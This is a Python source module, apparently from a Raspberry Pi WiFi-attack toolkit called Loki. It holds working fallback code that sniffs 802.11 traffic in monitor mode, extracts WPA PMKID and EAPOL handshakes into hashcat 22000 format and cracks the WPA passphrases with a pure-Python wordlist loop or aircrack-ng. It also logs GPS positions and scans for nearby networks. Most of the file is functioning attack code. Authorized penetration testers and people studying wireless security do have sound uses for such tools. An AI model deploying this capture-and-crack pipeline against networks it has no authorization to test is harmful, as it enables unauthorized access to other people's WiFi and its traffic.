"""Stdlib-only stand-ins for Loki's capture engines.

When an engine's native binary is absent (or exits right away), the
supervisor runs one of these helpers instead so the engine still works:

- Sniffer: AF_PACKET + iw monitor-mode sniffer writing a classic pcap
- convert_captures: pcap/pcapng 802.11 -> hashcat 22000 (PMKID + EAPOL)
- crack_22000 / aircrack_ng: wordlist crack loop (pure Python or aircrack-ng)
- GpsReader: gpsd over TCP 2947 or NMEA lines from a serial GPS
- ScanStandin: iw / nmcli / iwlist / netsh wifi scan fallback
- http_post_multipart: urllib multipart uploader (no requests needed)

Everything here imports only the standard library so a missing optional
package can never stop Loki from booting.
"""

from __future__ import annotations

import glob
import hashlib
import hmac
import json
import os
import re
import select
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
from pathlib import Path

PCAP_MAGIC = 0xA1B2C3D4
PCAP_NS_MAGIC = 0xA1B23C4D
LINKTYPE_ETHERNET = 1
LINKTYPE_IEEE802_11 = 105
LINKTYPE_RADIOTAP = 127
_SBIN_DIRS = ("/usr/local/sbin", "/usr/sbin", "/sbin")


def _find_bin(name: str) -> str | None:
    """Locate a binary even when PATH lacks /usr/sbin (SSH, cron, non-login shells)."""
    found = shutil.which(name)
    if found:
        return found
    for directory in _SBIN_DIRS:
        candidate = os.path.join(directory, name)
        if os.path.isfile(candidate) and os.access(candidate, os.X_OK):
            return candidate
    return None


# Classic pcap writer (used by the Python sniffer)

def pcap_header(linktype: int) -> bytes:
    return struct.pack("<IHHiIII", PCAP_MAGIC, 2, 4, 0, 0, 65535, linktype)


def pcap_record(frame: bytes, ts: float | None = None) -> bytes:
    ts = time.time() if ts is None else float(ts)
    sec = int(ts)
    usec = max(0, min(999999, int((ts - sec) * 1_000_000)))
    return struct.pack("<IIII", sec, usec, len(frame), len(frame)) + frame


# pcap / pcapng readers

def _iter_pcap(data: bytes):
    if len(data) < 24:
        return
    magic = struct.unpack_from("<I", data, 0)[0]
    if magic in (PCAP_MAGIC, PCAP_NS_MAGIC):
        endian = "<"
    elif magic in (0xD4C3B2A1, 0x4D3CB2A1):
        endian = ">"
    else:
        return
    linktype = struct.unpack_from(endian + "I", data, 20)[0]
    offset = 24
    size = len(data)
    while offset + 16 <= size:
        _, _, incl_len, _ = struct.unpack_from(endian + "IIII", data, offset)
        offset += 16
        if incl_len <= 0 or offset + incl_len > size:
            break
        yield linktype, data[offset:offset + incl_len]
        offset += incl_len


def _iter_pcapng(data: bytes):
    offset = 0
    endian = "<"
    linktypes: list[int] = []
    size = len(data)
    while offset + 12 <= size:
        block_type = struct.unpack_from(endian + "I", data, offset)[0]
        if block_type == 0x0A0D0D0A:
            bom = data[offset + 8:offset + 12]
            endian = "<" if bom == b"\x4d\x3c\x2b\x1a" else ">"
        block_len = struct.unpack_from(endian + "I", data, offset + 4)[0]
        if block_len < 12 or offset + block_len > size:
            break
        if block_type == 1 and block_len >= 20:
            linktypes.append(struct.unpack_from(endian + "H", data, offset + 8)[0])
        elif block_type == 6 and block_len >= 32:
            iface, _ts_hi, _ts_lo, cap_len, _orig = struct.unpack_from(
                endian + "IIIII", data, offset + 8
            )
            linktype = linktypes[iface] if iface < len(linktypes) else LINKTYPE_IEEE802_11
            start = offset + 28
            yield linktype, data[start:start + cap_len]
        elif block_type == 3 and block_len >= 16:
            orig_len = struct.unpack_from(endian + "I", data, offset + 8)[0]
            linktype = linktypes[0] if linktypes else LINKTYPE_IEEE802_11
            yield linktype, data[offset + 12:offset + 12 + orig_len]
        offset += block_len


def iter_frames(path) -> list[tuple[int, bytes]]:
    """Return [(linktype, frame)] for a classic pcap or pcapng file."""
    try:
        data = Path(path).read_bytes()
    except OSError:
        return []
    if data[:4] == b"\x0a\x0d\x0d\x0a":
        return list(_iter_pcapng(data))
    return list(_iter_pcap(data))


# 802.11 -> hashcat 22000

def strip_radiotap(frame: bytes) -> bytes:
    if len(frame) >= 8 and frame[0] == 0 and frame[1] == 0:
        radiotap_len = struct.unpack_from("<H", frame, 2)[0]
        if 8 <= radiotap_len <= 128 and radiotap_len <= len(frame):
            return frame[radiotap_len:]
    return frame


def find_pmkid_kde(keydata: bytes) -> bytes | None:
    pos = 0
    while pos + 2 <= len(keydata):
        tag = keydata[pos]
        length = keydata[pos + 1]
        body = keydata[pos + 2:pos + 2 + length]
        if tag == 0xDD and len(body) >= 20 and body[:3] == b"\x00\x0f\xac" and body[3] == 0x04:
            return bytes(body[4:20])
        pos += 2 + length
    return None


def _find_ssid_ie(frame: bytes, start: int) -> bytes | None:
    pos = start
    while pos + 2 <= len(frame):
        tag = frame[pos]
        length = frame[pos + 1]
        body = frame[pos + 2:pos + 2 + length]
        if tag == 0:
            return bytes(body)
        pos += 2 + length
    return None


def parse_dot11(frame: bytes) -> dict | None:
    """Extract beacon SSIDs and EAPOL key messages from one 802.11 frame."""
    if len(frame) < 24:
        return None
    fc = frame[0] | (frame[1] << 8)
    ftype = (fc >> 2) & 3
    subtype = (fc >> 4) & 0x0F
    if ftype == 0 and subtype in (5, 8):  # probe response, beacon: fixed params are 12 bytes
        ssid = _find_ssid_ie(frame, 36)
        return {"type": "beacon", "bssid": bytes(frame[10:16]), "ssid": ssid}
    if ftype != 2:
        return None
    tods = bool(fc & 0x0100)
    fromds = bool(fc & 0x0200)
    header = 24
    if subtype & 0x08:  # QoS data
        header += 2
    if tods and fromds:
        header += 6
    if len(frame) < header + 8:
        return None
    llc = frame[header:header + 8]
    if llc[:3] != b"\xaa\xaa\x03" or (llc[6] << 8 | llc[7]) != 0x888E:
        return None
    eapol = bytes(frame[header + 8:])
    if len(eapol) < 99 or eapol[1] != 3:  # EAPOL-Key
        return None
    declared = struct.unpack_from(">H", eapol, 2)[0]
    eapol = eapol[:4 + declared] if declared >= 95 else eapol
    keyinfo = struct.unpack_from(">H", eapol, 5)[0]
    replay = eapol[9:17]
    nonce = eapol[17:49]
    mic = eapol[81:97] if len(eapol) >= 99 else b""
    kd_len = struct.unpack_from(">H", eapol, 97)[0] if len(eapol) >= 99 else 0
    keydata = eapol[99:99 + kd_len]
    if fromds:
        ap, sta = bytes(frame[10:16]), bytes(frame[4:10])
    elif tods:
        ap, sta = bytes(frame[4:10]), bytes(frame[10:16])
    else:
        ap, sta = bytes(frame[10:16]), bytes(frame[16:22])
    ack = bool(keyinfo & 0x0080)
    mic_flag = bool(keyinfo & 0x0100)
    secure = bool(keyinfo & 0x0040)
    if ack and not mic_flag:
        msg = 1
    elif mic_flag and not ack and not secure:
        msg = 2
    elif mic_flag and ack and not secure:
        msg = 3
    elif mic_flag and secure:
        msg = 4
    else:
        return None
    return {
        "type": "eapol", "msg": msg, "ap": ap, "sta": sta, "replay": replay,
        "nonce": nonce, "mic": mic, "eapol": eapol, "keyinfo": keyinfo,
        "keydata": keydata,
    }


def _hex(data: bytes) -> str:
    return bytes(data).hex()


def convert_capture_files(capture_files) -> list[str]:
    """Return hashcat 22000 lines extracted from pcap/pcapng capture files."""
    ssids: dict[bytes, bytes] = {}
    m1: dict[tuple, dict] = {}
    m2: dict[tuple, dict] = {}
    pmkids: list[tuple[bytes, bytes, bytes]] = []
    for path in capture_files:
        for linktype, raw in iter_frames(path):
            if linktype == LINKTYPE_RADIOTAP:
                frame = strip_radiotap(raw)
            elif linktype == LINKTYPE_IEEE802_11:
                frame = raw
            else:
                continue
            record = parse_dot11(frame)
            if not record:
                continue
            if record["type"] == "beacon" and record.get("ssid"):
                ssids[record["bssid"]] = record["ssid"]
            elif record["type"] == "eapol":
                key = (record["ap"], record["sta"], record["replay"])
                if record["msg"] == 1:
                    m1[key] = record
                    pmkid = find_pmkid_kde(record.get("keydata", b""))
                    if pmkid:
                        pmkids.append((pmkid, record["ap"], record["sta"]))
                elif record["msg"] == 2:
                    m2[key] = record
    lines: list[str] = []
    seen: set[str] = set()
    for pmkid, ap, sta in pmkids:
        ssid = ssids.get(ap, b"")
        line = f"WPA*01*{_hex(pmkid)}*{_hex(ap)}*{_hex(sta)}*{_hex(ssid)}***"
        if line not in seen:
            seen.add(line)
            lines.append(line)
    for key, rec2 in m2.items():
        rec1 = m1.get(key)
        if not rec1:
            continue
        eapol = bytearray(rec2["eapol"])
        mic = bytes(eapol[81:97])
        eapol[81:97] = b"\x00" * 16
        version = rec2.get("keyinfo", 0) & 0x0007
        mic_type = 0 if version == 1 else 2
        ssid = ssids.get(rec2["ap"], b"")
        line = (
            f"WPA*02*{_hex(mic)}*{_hex(rec2['ap'])}*{_hex(rec2['sta'])}*{_hex(ssid)}*"
            f"{_hex(rec1['nonce'])}*{bytes(eapol).hex()}*{len(eapol)}*{mic_type}"
        )
        if line not in seen:
            seen.add(line)
            lines.append(line)
    return lines


def convert_captures(capture_files, out_path) -> dict:
    """Write hashcat 22000 lines from capture files to out_path."""
    lines = convert_capture_files(capture_files)
    out = Path(out_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text("\n".join(lines) + ("\n" if lines else ""), encoding="utf-8")
    return {
        "lines": len(lines),
        "pmkid": sum(1 for line in lines if line.startswith("WPA*01*")),
        "eapol": sum(1 for line in lines if line.startswith("WPA*02*")),
        "files": [str(p) for p in capture_files],
    }


# 22000 parser + wordlist cracker

def parse_22000(line: str) -> dict | None:
    parts = line.strip().split("*")
    if len(parts) < 7 or parts[0] != "WPA":
        return None
    try:
        if parts[1] == "01":
            return {
                "type": "pmkid", "pmkid": bytes.fromhex(parts[2]),
                "ap": bytes.fromhex(parts[3]), "sta": bytes.fromhex(parts[4]),
                "ssid": bytes.fromhex(parts[5]),
            }
        if parts[1] == "02" and len(parts) >= 10:
            return {
                "type": "eapol", "mic": bytes.fromhex(parts[2]),
                "ap": bytes.fromhex(parts[3]), "sta": bytes.fromhex(parts[4]),
                "ssid": bytes.fromhex(parts[5]), "anonce": bytes.fromhex(parts[6]),
                "eapol": bytes.fromhex(parts[7]),
                "mic_type": int(parts[9]) if parts[9].isdigit() else 2,
            }
    except (ValueError, IndexError):
        return None
    return None


def _prf512(pmk: bytes, label: bytes, data: bytes) -> bytes:
    out = b""
    counter = 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([counter]), hashlib.sha1).digest()
        counter += 1
    return out[:64]


def verify_psk(entry: dict, psk: bytes) -> bool:
    pmk = hashlib.pbkdf2_hmac("sha1", psk, entry["ssid"], 4096, 32)
    if entry["type"] == "pmkid":
        calc = hmac.new(pmk, b"PMK Name" + entry["ap"] + entry["sta"], hashlib.sha1).digest()[:16]
        return hmac.compare_digest(calc, entry["pmkid"])
    eapol = entry["eapol"]
    if len(eapol) < 49:
        return False
    snonce = eapol[17:49]
    anonce = entry["anonce"]
    ap, sta = entry["ap"], entry["sta"]
    data = min(ap, sta) + max(ap, sta) + min(anonce, snonce) + max(anonce, snonce)
    ptk = _prf512(pmk, b"Pairwise key expansion", data)
    kck = ptk[:16]
    algo = hashlib.md5 if entry.get("mic_type", 2) == 0 else hashlib.sha1
    calc = hmac.new(kck, eapol, algo).digest()[:16]
    return hmac.compare_digest(calc, entry["mic"])


def crack_22000(hash_path, wordlist, potfile=None, deadline_seconds: float = 20.0,
                max_words: int | None = None) -> dict:
    """Try wordlist entries against every WPA* line; append cracks to potfile."""
    result = {"cracked": [], "tried": 0, "hashes": 0, "detail": ""}
    try:
        text = Path(hash_path).read_text(encoding="utf-8", errors="replace")
    except OSError:
        result["detail"] = "no 22000 hash file yet"
        return result
    entries = [e for e in (parse_22000(line) for line in text.splitlines()) if e]
    result["hashes"] = len(entries)
    if not entries:
        result["detail"] = "no hashes parsed"
        return result
    try:
        wordlist_path = Path(wordlist).expanduser()
        handle = wordlist_path.open("r", encoding="utf-8", errors="replace")
    except OSError:
        result["detail"] = f"wordlist not found: {wordlist}"
        return result
    deadline = time.monotonic() + max(0.01, float(deadline_seconds))
    found_keys: set[tuple] = set()
    try:
        with handle:
            for raw in handle:
                if time.monotonic() > deadline:
                    result["detail"] = f"paused after {result['tried']} words"
                    break
                if max_words is not None and result["tried"] >= max_words:
                    break
                word = raw.rstrip("\r\n")
                if not word:
                    continue
                psk = word.encode("utf-8", "ignore")
                result["tried"] += 1
                for entry in entries:
                    key = (entry["type"], entry["ap"], entry["sta"], entry["ssid"], word)
                    if key in found_keys:
                        continue
                    if verify_psk(entry, psk):
                        found_keys.add(key)
                        ssid = entry["ssid"].decode("utf-8", "replace")
                        record = {
                            "ssid": ssid, "passwd": word,
                            "mac": entry["ap"].hex(), "client": entry["sta"].hex(),
                            "type": entry["type"],
                        }
                        result["cracked"].append(record)
                        if potfile:
                            try:
                                pot = Path(potfile)
                                pot.parent.mkdir(parents=True, exist_ok=True)
                                with pot.open("a", encoding="utf-8") as fh:
                                    fh.write(f"{entry['ap'].hex()}:{entry['sta'].hex()}:{ssid}:{word}\n")
                            except OSError:
                                pass
    finally:
        pass
    if not result["detail"]:
        result["detail"] = f"tried {result['tried']} words, {len(result['cracked'])} cracked"
    return result


def aircrack_ng(pcap_files, wordlist, timeout: float = 20.0) -> dict | None:
    """Run aircrack-ng over pcap files when it is installed. Returns None if absent."""
    exe = _find_bin("aircrack-ng")
    if not exe:
        return None
    for path in pcap_files:
        cmd = [exe, "-q", "-w", str(wordlist), str(path)]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        except Exception:
            continue
        match = re.search(r"KEY FOUND!\s*\[\s*(.+?)\s*\]", proc.stdout or "")
        if match:
            return {"key": match.group(1), "pcap": str(path)}
    return None


# Stdin-free multipart uploader (stdlib only)

def http_post_multipart(url: str, fields: dict, file_field: str, filename: str,
                        data: bytes, timeout: float = 30.0) -> tuple[int, bytes]:
    boundary = "----LokiBoundary" + hashlib.md5(
        f"{time.time()}-{filename}".encode("utf-8", "ignore")
    ).hexdigest()
    chunks: list[bytes] = []
    for key, value in (fields or {}).items():
        chunks.append(
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{key}\"\r\n\r\n{value}\r\n".encode("utf-8")
        )
    chunks.append(
        (
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_field}\"; "
            f"filename=\"{filename}\"\r\nContent-Type: application/octet-stream\r\n\r\n"
        ).encode("utf-8")
    )
    chunks.append(data)
    chunks.append(f"\r\n--{boundary}--\r\n".encode("utf-8"))
    request = urllib.request.Request(
        url, data=b"".join(chunks),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return int(response.status), response.read(4096)
    except urllib.error.HTTPError as exc:
        return int(exc.code), b""
    except Exception as exc:
        return 0, str(exc).encode("utf-8", "replace")


# GPS: gpsd TCP 2947 or NMEA over serial

def parse_nmea(line: str) -> tuple[float, float] | None:
    """Parse a GGA or RMC NMEA sentence into (lat, lon)."""
    line = (line or "").strip()
    if not line.startswith("$"):
        return None
    body = line.split("*")[0]
    parts = body.split(",")
    if len(parts) < 7:
        return None
    kind = parts[0][-3:]

    def to_degrees(value: str, hemi: str):
        if not value or not hemi:
            return None
        try:
            dot = value.index(".")
            degrees = int(value[:dot - 2])
            minutes = float(value[dot - 2:])
        except (ValueError, IndexError):
            return None
        result = degrees + minutes / 60.0
        return -result if hemi in ("S", "W") else result

    if kind == "GGA" and len(parts) >= 7 and parts[6] in ("1", "2", "4", "5"):
        lat = to_degrees(parts[2], parts[3])
        lon = to_degrees(parts[4], parts[5])
    elif kind == "RMC" and len(parts) >= 7 and parts[2] == "A":
        lat = to_degrees(parts[3], parts[4])
        lon = to_degrees(parts[5], parts[6])
    else:
        return None
    if lat is None or lon is None:
        return None
    return lat, lon


def _serial_candidates(device: str | None = None) -> list[str]:
    candidates: list[str] = []
    if device:
        candidates.append(str(device))
    for pattern in ("/dev/ttyUSB*", "/dev/ttyACM*", "/dev/serial0", "/dev/gps*"):
        candidates.extend(sorted(glob.glob(pattern)))
    seen: list[str] = []
    for path in candidates:
        if path and path not in seen and os.path.exists(path):
            seen.append(path)
    return seen


class GpsReader:
    """Background reader that logs TPV fixes to the gps track JSONL file."""

    def __init__(self, track_path, host: str = "127.0.0.1", port: int = 2947,
                 device: str | None = None, poll: float = 2.0):
        self.track_path = Path(track_path)
        self.host = host
        self.port = int(port)
        self.device = device
        self.poll = max(0.05, float(poll))
        self.source = ""
        self.fix = None
        self.lines = 0
        self.error = ""
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()

    def start(self) -> None:
        if self._thread is None or not self._thread.is_alive():
            self._thread = threading.Thread(target=self._run, name="loki-gps", daemon=True)
            self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1.5)

    def _record(self, lat: float, lon: float, source: str) -> None:
        with self._lock:
            if self._stop.is_set():
                return
            self.fix = {"lat": lat, "lon": lon}
            self.source = source
            self.error = ""
            try:
                self.track_path.parent.mkdir(parents=True, exist_ok=True)
                with self.track_path.open("a", encoding="utf-8") as handle:
                    handle.write(json.dumps({"class": "TPV", "lat": lat, "lon": lon, "time": time.time()}) + "\n")
                self.lines += 1
            except OSError:
                pass

    def _poll_gpsd(self) -> bool:
        try:
            sock = socket.create_connection((self.host, self.port), timeout=1.5)
        except OSError as exc:
            self.error = f"gpsd {self.host}:{self.port} unreachable: {exc}"
            return False
        try:
            sock.settimeout(1.5)
            sock.sendall(b'?WATCH={"enable":true,"json":true};\n')
            buffer = b""
            deadline = time.monotonic() + 3.0
            while not self._stop.is_set() and time.monotonic() < deadline:
                try:
                    chunk = sock.recv(4096)
                except socket.timeout:
                    continue
                if not chunk:
                    break
                buffer += chunk
                while b"\n" in buffer:
                    raw, buffer = buffer.split(b"\n", 1)
                    try:
                        message = json.loads(raw.decode("utf-8", "replace"))
                    except ValueError:
                        continue
                    if message.get("class") == "TPV" and "lat" in message and "lon" in message:
                        self._record(float(message["lat"]), float(message["lon"]), f"gpsd {self.host}:{self.port}")
                        return True
            return True
        except OSError as exc:
            self.error = f"gpsd read failed: {exc}"
            return False
        finally:
            try:
                sock.close()
            except OSError:
                pass

    def _poll_serial(self) -> bool:
        devices = _serial_candidates(self.device)
        if not devices:
            if not self.error:
                self.error = "no gpsd on 127.0.0.1:2947 and no serial GPS device"
            return False
        dev = devices[0]
        fd = None
        try:
            fd = os.open(dev, os.O_RDONLY | os.O_NOCTTY | os.O_NONBLOCK)
            try:
                import termios
                attrs = termios.tcgetattr(fd)
                speed = getattr(termios, "B9600", None)
                if speed is not None:
                    attrs[4] = attrs[5] = speed
                    termios.tcsetattr(fd, termios.TCSANOW, attrs)
            except Exception:
                pass
            buffer = b""
            deadline = time.monotonic() + 2.0
            while not self._stop.is_set() and time.monotonic() < deadline:
                try:
                    ready, _, _ = select.select([fd], [], [], 0.3)
                except Exception:
                    break
                if not ready:
                    continue
                chunk = os.read(fd, 512)
                if not chunk:
                    break
                buffer += chunk
                while b"\n" in buffer:
                    raw, buffer = buffer.split(b"\n", 1)
                    fix = parse_nmea(raw.decode("ascii", "replace"))
                    if fix:
                        self._record(fix[0], fix[1], f"nmea {dev}")
                        return True
            self.error = f"no NMEA fix from {dev}"
            return True
        except OSError as exc:
            self.error = f"serial GPS {dev}: {exc}"
            return False
        finally:
            if fd is not None:
                try:
                    os.close(fd)
                except OSError:
                    pass

    def _run(self) -> None:
        while not self._stop.is_set():
            if not self._poll_gpsd():
                self._poll_serial()
            self._stop.wait(self.poll)

    def stats(self) -> dict:
        with self._lock:
            return {
                "source": self.source,
                "fix": dict(self.fix) if self.fix else None,
                "lines": self.lines,
                "error": self.error,
            }


# AF_PACKET + iw sniffer

def looks_radiotap(frame: bytes) -> bool:
    if len(frame) < 8 or frame[0] != 0 or frame[1] != 0:
        return False
    length = struct.unpack_from("<H", frame, 2)[0]
    return 8 <= length <= 128 and length <= len(frame)


class Sniffer:
    """Raw 802.11 capture: AF_PACKET socket + iw monitor mode/channel hop on Linux."""

    def __init__(self, iface: str, out_path, hop: bool = True, channels=(1, 6, 11)):
        self.iface = iface
        self.out_path = Path(out_path)
        self.hop = hop
        self.channels = tuple(channels)
        self.frames = 0
        self.bytes = 0
        self.mode = "starting"
        self.monitor = False
        self.error = ""
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()

    def start(self) -> None:
        if self._thread is None or not self._thread.is_alive():
            self._thread = threading.Thread(target=self._run, name=f"loki-sniff-{self.iface}", daemon=True)
            self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1.5)

    def _iw(self, *args) -> bool:
        iw = _find_bin("iw")
        if not iw:
            return False
        try:
            subprocess.run([iw, *args], capture_output=True, timeout=3)
            return True
        except Exception:
            return False

    def _iw_output(self, *args) -> str:
        iw = _find_bin("iw")
        if not iw:
            return ""
        try:
            proc = subprocess.run([iw, *args], capture_output=True, text=True, timeout=3)
            return (proc.stdout or "") + (proc.stderr or "")
        except Exception:
            return ""

    def _ip(self, *args) -> None:
        ip = _find_bin("ip")
        if not ip:
            return
        try:
            subprocess.run([ip, *args], capture_output=True, timeout=3)
        except Exception:
            pass

    def _is_monitor(self) -> bool:
        return "type monitor" in self._iw_output("dev", self.iface, "info")

    def _prepare_monitor(self) -> None:
        """Bring the interface to monitor mode: down, set type, up, verify."""
        if self._is_monitor():
            self._ip("link", "set", "dev", self.iface, "up")
            return
        if _find_bin("iw") is None:
            self.error = "iw not installed: staying in the interface's current mode"
            return
        self._ip("link", "set", "dev", self.iface, "down")
        self._iw("dev", self.iface, "set", "type", "monitor")
        self._iw("dev", self.iface, "set", "monitor", "none")
        self._ip("link", "set", "dev", self.iface, "up")
        if not self._is_monitor():
            self.error = f"iw could not switch {self.iface} to monitor mode: staying in current mode"

    def _run_linux(self) -> None:
        try:
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
            sock.bind((self.iface, 0))
            sock.settimeout(0.4)
        except OSError as exc:
            self.error = f"AF_PACKET on {self.iface}: {exc}"
            self.mode = "poll"
            self._poll_loop()
            return
        self._prepare_monitor()
        self.monitor = self._is_monitor()
        linktype = None
        self.out_path.parent.mkdir(parents=True, exist_ok=True)
        hop_index = 0
        next_hop = time.monotonic() + 0.5
        try:
            with self.out_path.open("wb") as handle:
                while not self._stop.is_set():
                    now = time.monotonic()
                    if self.hop and now >= next_hop:
                        channel = self.channels[hop_index % len(self.channels)]
                        self._iw("dev", self.iface, "set", "channel", str(channel))
                        hop_index += 1
                        next_hop = now + 0.5
                    try:
                        frame = sock.recv(65535)
                    except socket.timeout:
                        continue
                    except OSError:
                        continue
                    if not frame:
                        continue
                    if linktype is None:
                        if looks_radiotap(frame):
                            linktype = LINKTYPE_RADIOTAP
                        elif self.monitor:
                            linktype = LINKTYPE_IEEE802_11
                        else:
                            linktype = LINKTYPE_ETHERNET
                        handle.write(pcap_header(linktype))
                        self.mode = "af_packet"
                    handle.write(pcap_record(frame))
                    handle.flush()
                    with self._lock:
                        self.frames += 1
                        self.bytes += len(frame)
        except OSError as exc:
            self.error = f"sniffer write failed: {exc}"
            self.mode = "poll"
            self._poll_loop()
        finally:
            try:
                sock.close()
            except OSError:
                pass

    def _poll_loop(self) -> None:
        while not self._stop.is_set():
            self._stop.wait(1.0)

    def _run(self) -> None:
        if sys.platform.startswith("linux"):
            self._run_linux()
        else:
            self.mode = "poll"
            self.error = "AF_PACKET sniffer needs Linux + root (run on the Pi)"
            self._poll_loop()

    def stats(self) -> dict:
        with self._lock:
            return {"frames": self.frames, "bytes": self.bytes, "mode": self.mode, "error": self.error}


# WiFi scan fallbacks (iw / nmcli / iwlist / netsh)

def parse_iw_scan(text: str) -> list[dict]:
    networks: list[dict] = []
    current: dict | None = None
    for line in (text or "").splitlines():
        stripped = line.strip()
        if stripped.startswith("BSS "):
            if current and current.get("ssid"):
                networks.append(current)
            bssid = stripped.split()[1].split("(")[0] if len(stripped.split()) > 1 else ""
            current = {"bssid": bssid, "ssid": ""}
        elif stripped.startswith("SSID:") and current is not None:
            current["ssid"] = stripped.split("SSID:", 1)[1].strip()
    if current and current.get("ssid"):
        networks.append(current)
    return networks


def parse_netsh(text: str) -> list[dict]:
    networks: list[dict] = []
    for line in (text or "").splitlines():
        match = re.match(r"^\s*SSID\s+\d+\s*:\s*(.+?)\s*$", line)
        if match and match.group(1):
            networks.append({"bssid": "", "ssid": match.group(1)})
    return networks


def parse_nmcli(text: str) -> list[dict]:
    networks: list[dict] = []
    for line in (text or "").splitlines():
        name = line.replace("\\:", ":").strip()
        if name:
            networks.append({"bssid": "", "ssid": name})
    return networks


def parse_iwlist(text: str) -> list[dict]:
    networks: list[dict] = []
    for line in (text or "").splitlines():
        match = re.search(r'ESSID:"(.*)"', line)
        if match and match.group(1):
            networks.append({"bssid": "", "ssid": match.group(1)})
    return networks


def _run_quiet(cmd: list[str], timeout: float = 6.0) -> str:
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
    except Exception:
        return ""
    return proc.stdout or ""


def scan_once(iface: str = "wlan0", runner=None, timeout: float = 6.0) -> dict:
    """Run whichever scan command exists; returns {source, networks}."""
    runner = runner or (lambda cmd: _run_quiet(cmd, timeout=timeout))
    attempts: list[tuple[str, list[str], object]] = []
    if sys.platform.startswith("win"):
        attempts.append(("netsh", ["netsh", "wlan", "show", "networks"], parse_netsh))
    if sys.platform.startswith("linux"):
        for tool, cmd, parser in (
            ("iw", ["iw", "dev", iface, "scan"], parse_iw_scan),
            ("nmcli", ["nmcli", "-t", "-f", "SSID", "dev", "wifi"], parse_nmcli),
            ("iwlist", ["iwlist", iface, "scan"], parse_iwlist),
        ):
            exe = _find_bin(tool)
            if exe:
                attempts.append((tool, [exe, *cmd[1:]], parser))
    for source, cmd, parser in attempts:
        text = runner(cmd)
        networks = parser(text or "")
        if networks:
            return {"source": source, "networks": networks}
    return {"source": "none", "networks": []}


class ScanStandin:
    """Periodic scan fallback for wifite / airgeddon / kismet."""

    def __init__(self, name: str, out_path, iface: str = "wlan1", interval: float = 20.0):
        self.name = name
        self.out_path = Path(out_path)
        self.iface = iface
        self.interval = max(0.2, float(interval))
        self.source = ""
        self.count = 0
        self.last_error = ""
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()

    def start(self) -> None:
        if self._thread is None or not self._thread.is_alive():
            self._thread = threading.Thread(target=self._run, name=f"loki-scan-{self.name}", daemon=True)
            self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1.5)

    def scan_once_public(self) -> dict:
        result = scan_once(self.iface)
        if self._stop.is_set():
            return result
        with self._lock:
            self.source = result["source"]
            self.count = len(result["networks"])
            if self.count:
                self.last_error = ""
            elif result["source"] == "none":
                self.last_error = "no wifi scan tool (iw/nmcli/iwlist/netsh) available"
        try:
            self.out_path.parent.mkdir(parents=True, exist_ok=True)
            payload = {"engine": self.name, "updated": time.time(), "source": result["source"],
                       "networks": result["networks"], "count": self.count}
            self.out_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
        except OSError as exc:
            with self._lock:
                self.last_error = f"scan write failed: {exc}"
        return result

    def _run(self) -> None:
        while not self._stop.is_set():
            try:
                self.scan_once_public()
            except Exception as exc:
                with self._lock:
                    self.last_error = f"{type(exc).__name__}: {exc}"
            self._stop.wait(self.interval)

    def stats(self) -> dict:
        with self._lock:
            return {"source": self.source, "count": self.count, "error": self.last_error}


def write_queue(path, pending: list[str]) -> None:
    target = Path(path)
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(
        json.dumps({"updated": time.time(), "pending": list(pending)}, indent=2),
        encoding="utf-8",
    )


class CrackWorker:
    """Background wordlist crack loop so a slow crack never blocks a tick."""

    def __init__(self, hash_path, wordlist, potfile=None, slice_seconds: float = 4.0,
                 pcap_dir=None):
        self.hash_path = Path(hash_path)
        self.wordlist = str(wordlist)
        self.potfile = potfile
        self.slice_seconds = max(0.05, float(slice_seconds))
        self.pcap_dir = Path(pcap_dir) if pcap_dir else None
        self.cracked: list[dict] = []
        self.tried = 0
        self.detail = "starting"
        self.error = ""
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._lock = threading.Lock()

    def start(self) -> None:
        if self._thread is None or not self._thread.is_alive():
            self._thread = threading.Thread(target=self._run, name="loki-crack", daemon=True)
            self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1.5)

    def _pcap_files(self) -> list:
        if not self.pcap_dir or not self.pcap_dir.exists():
            return []
        return sorted(self.pcap_dir.glob("*.pcap")) + sorted(self.pcap_dir.glob("*.cap"))

    def _run(self) -> None:
        while not self._stop.is_set():
            try:
                if not self.hash_path.exists() or self.hash_path.stat().st_size == 0:
                    with self._lock:
                        self.detail = "waiting for 22000 hashes"
                    self._stop.wait(1.0)
                    continue
                result = crack_22000(
                    self.hash_path, self.wordlist, self.potfile,
                    deadline_seconds=self.slice_seconds,
                )
                with self._lock:
                    self.tried = int(result.get("tried", 0))
                    self.detail = str(result.get("detail", ""))
                    for record in result.get("cracked", []):
                        if record not in self.cracked:
                            self.cracked.append(record)
                    self.error = ""
                if result.get("cracked"):
                    self._stop.wait(1.0)
                    continue
                if _find_bin("aircrack-ng"):
                    pcaps = self._pcap_files()
                    if pcaps:
                        hit = aircrack_ng(pcaps, self.wordlist, timeout=self.slice_seconds)
                        if hit:
                            with self._lock:
                                self.detail = f"aircrack-ng cracked: {hit['key']}"
                self._stop.wait(0.5)
            except Exception as exc:
                with self._lock:
                    self.error = f"{type(exc).__name__}: {exc}"
                self._stop.wait(1.0)

    def stats(self) -> dict:
        with self._lock:
            return {
                "cracked": list(self.cracked), "tried": self.tried,
                "detail": self.detail, "error": self.error,
            }
